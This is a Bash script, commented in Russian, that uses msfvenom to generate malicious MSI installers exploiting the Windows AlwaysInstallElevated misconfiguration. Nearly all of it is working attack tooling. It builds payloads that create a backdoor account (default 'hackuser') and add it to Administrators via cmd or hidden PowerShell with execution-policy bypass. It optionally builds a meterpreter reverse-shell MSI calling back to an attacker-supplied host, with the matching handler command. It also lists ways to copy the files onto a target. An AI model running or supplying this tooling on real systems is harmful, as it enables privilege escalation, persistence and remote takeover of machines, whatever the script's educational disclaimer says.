#!/bin/bash

# ========================================================================
# LEGAL NOTICE / ПРАВОВОЕ УВЕДОМЛЕНИЕ
# ========================================================================
# This software is for EDUCATIONAL and AUTHORIZED TESTING ONLY!
# Read LICENSE.md before use. User is responsible for legal compliance.
# 
# Данное ПО только для ОБРАЗОВАТЕЛЬНЫХ и АВТОРИЗОВАННЫХ ТЕСТОВ!
# Прочтите LICENSE.md перед использованием. Пользователь несет ответственность.
# ========================================================================

# MSI Generator для AlwaysInstallElevated эксплойта
# Использует msfvenom для создания MSI файлов с различными пейлоадами

# Цвета для вывода
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

echo -e "${BLUE}=== MSI Generator для AlwaysInstallElevated ===${NC}"
echo

# Проверяем наличие msfvenom
if ! command -v msfvenom &> /dev/null; then
    echo -e "${RED}[!] msfvenom не найден. Установите Metasploit Framework${NC}"
    echo -e "${YELLOW}[*] Ubuntu/Debian: apt install metasploit-framework${NC}"
    echo -e "${YELLOW}[*] Arch: pacman -S metasploit${NC}"
    echo -e "${YELLOW}[*] Или используйте Docker: docker run --rm -v \$(pwd):/data metasploitframework/metasploit-framework${NC}"
    exit 1
fi

echo -e "${GREEN}[+] msfvenom найден${NC}"

# Параметры по умолчанию
DEFAULT_USERNAME="hackuser"
DEFAULT_PASSWORD="P@ssw0rd123!"
DEFAULT_OUTPUT_DIR="."

# Получаем параметры от пользователя
read -p "Имя пользователя (по умолчанию: $DEFAULT_USERNAME): " USERNAME
read -s -p "Пароль (по умолчанию: $DEFAULT_PASSWORD): " PASSWORD
echo
read -p "Директория для сохранения (по умолчанию: $DEFAULT_OUTPUT_DIR): " OUTPUT_DIR

# Используем значения по умолчанию если не введены
USERNAME=${USERNAME:-$DEFAULT_USERNAME}
PASSWORD=${PASSWORD:-$DEFAULT_PASSWORD}
OUTPUT_DIR=${OUTPUT_DIR:-$DEFAULT_OUTPUT_DIR}

# Создаем директорию если не существует
mkdir -p "$OUTPUT_DIR"

echo
echo -e "${BLUE}[*] Параметры:${NC}"
echo -e "${YELLOW}    Пользователь: $USERNAME${NC}"
echo -e "${YELLOW}    Пароль: $PASSWORD${NC}"
echo -e "${YELLOW}    Директория: $OUTPUT_DIR${NC}"
echo

# Генерируем различные MSI файлы
echo -e "${BLUE}[*] Создаем MSI файлы...${NC}"

# 1. Простое добавление пользователя
echo -e "${YELLOW}[*] Создание простого MSI для добавления пользователя...${NC}"
msfvenom -p windows/adduser USER="$USERNAME" PASS="$PASSWORD" \
    -f msi -o "$OUTPUT_DIR/adduser_simple.msi" \
    --platform windows --arch x86 \
    2>/dev/null

if [ -f "$OUTPUT_DIR/adduser_simple.msi" ]; then
    echo -e "${GREEN}[+] Создан: adduser_simple.msi${NC}"
else
    echo -e "${RED}[-] Ошибка создания adduser_simple.msi${NC}"
fi

# 2. MSI с добавлением в администраторы через cmd
echo -e "${YELLOW}[*] Создание MSI с добавлением в администраторы...${NC}"
msfvenom -p windows/exec CMD="cmd.exe /c net user $USERNAME $PASSWORD /add && net localgroup administrators $USERNAME /add" \
    -f msi -o "$OUTPUT_DIR/adduser_admin.msi" \
    --platform windows --arch x86 \
    2>/dev/null

if [ -f "$OUTPUT_DIR/adduser_admin.msi" ]; then
    echo -e "${GREEN}[+] Создан: adduser_admin.msi${NC}"
else
    echo -e "${RED}[-] Ошибка создания adduser_admin.msi${NC}"
fi

# 3. MSI с PowerShell командой
echo -e "${YELLOW}[*] Создание MSI с PowerShell командой...${NC}"
POWERSHELL_CMD="powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -Command \"New-LocalUser -Name '$USERNAME' -Password (ConvertTo-SecureString '$PASSWORD' -AsPlainText -Force) -PasswordNeverExpires; Add-LocalGroupMember -Group 'Administrators' -Member '$USERNAME'\""

msfvenom -p windows/exec CMD="$POWERSHELL_CMD" \
    -f msi -o "$OUTPUT_DIR/adduser_powershell.msi" \
    --platform windows --arch x86 \
    2>/dev/null

if [ -f "$OUTPUT_DIR/adduser_powershell.msi" ]; then
    echo -e "${GREEN}[+] Создан: adduser_powershell.msi${NC}"
else
    echo -e "${RED}[-] Ошибка создания adduser_powershell.msi${NC}"
fi

# 4. MSI с обратным шеллом (для продвинутого тестирования)
echo -e "${YELLOW}[*] Хотите создать MSI с обратным шеллом? (y/N): ${NC}"
read -n 1 -r
echo
if [[ $REPLY =~ ^[Yy]$ ]]; then
    read -p "IP адрес для подключения: " LHOST
    read -p "Порт для подключения (по умолчанию 4444): " LPORT
    LPORT=${LPORT:-4444}
    
    echo -e "${YELLOW}[*] Создание MSI с reverse shell...${NC}"
    msfvenom -p windows/meterpreter/reverse_tcp LHOST="$LHOST" LPORT="$LPORT" \
        -f msi -o "$OUTPUT_DIR/reverse_shell.msi" \
        --platform windows --arch x86 \
        2>/dev/null
    
    if [ -f "$OUTPUT_DIR/reverse_shell.msi" ]; then
        echo -e "${GREEN}[+] Создан: reverse_shell.msi${NC}"
        echo -e "${YELLOW}[*] Для использования запустите: msfconsole -x \"use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set LHOST $LHOST; set LPORT $LPORT; run\"${NC}"
    else
        echo -e "${RED}[-] Ошибка создания reverse_shell.msi${NC}"
    fi
fi

# 5. Создаем информационный файл
echo -e "${YELLOW}[*] Создание информационного файла...${NC}"
cat > "$OUTPUT_DIR/msi_info.txt" << EOF
=== MSI Files Information ===
Создано: $(date)
Пользователь: $USERNAME
Пароль: $PASSWORD

Файлы:
1. adduser_simple.msi - Простое добавление пользователя
2. adduser_admin.msi - Добавление пользователя в администраторы через cmd
3. adduser_powershell.msi - Добавление через PowerShell
4. reverse_shell.msi - Обратный шелл (если создан)

Использование:
- Скопируйте MSI файлы на целевую Windows машину
- Запустите основной эксплойт скрипт
- MSI файлы будут использованы автоматически

Примечания:
- Все MSI файлы созданы для архитектуры x86 (совместимость)
- Файлы работают только при наличии уязвимости AlwaysInstallElevated
- Для тестирования в изолированной среде
EOF

echo -e "${GREEN}[+] Создан: msi_info.txt${NC}"

# Показываем результаты
echo
echo -e "${BLUE}[*] Созданные файлы:${NC}"
ls -la "$OUTPUT_DIR"/*.msi "$OUTPUT_DIR"/msi_info.txt 2>/dev/null | while read line; do
    echo -e "${GREEN}[+] $line${NC}"
done

echo
echo -e "${GREEN}[+] MSI файлы успешно созданы!${NC}"
echo -e "${YELLOW}[*] Скопируйте их на Windows машину и запустите основной эксплойт${NC}"
echo -e "${YELLOW}[*] Размер файлов:${NC}"
du -h "$OUTPUT_DIR"/*.msi 2>/dev/null

echo
echo -e "${BLUE}[*] Для передачи файлов на Windows можно использовать:${NC}"
echo -e "${YELLOW}    - scp *.msi user@target:/path/${NC}"
echo -e "${YELLOW}    - python3 -m http.server 8080 (затем wget на Windows)${NC}"
echo -e "${YELLOW}    - SMB share${NC}"
echo -e "${YELLOW}    - USB накопитель${NC}"
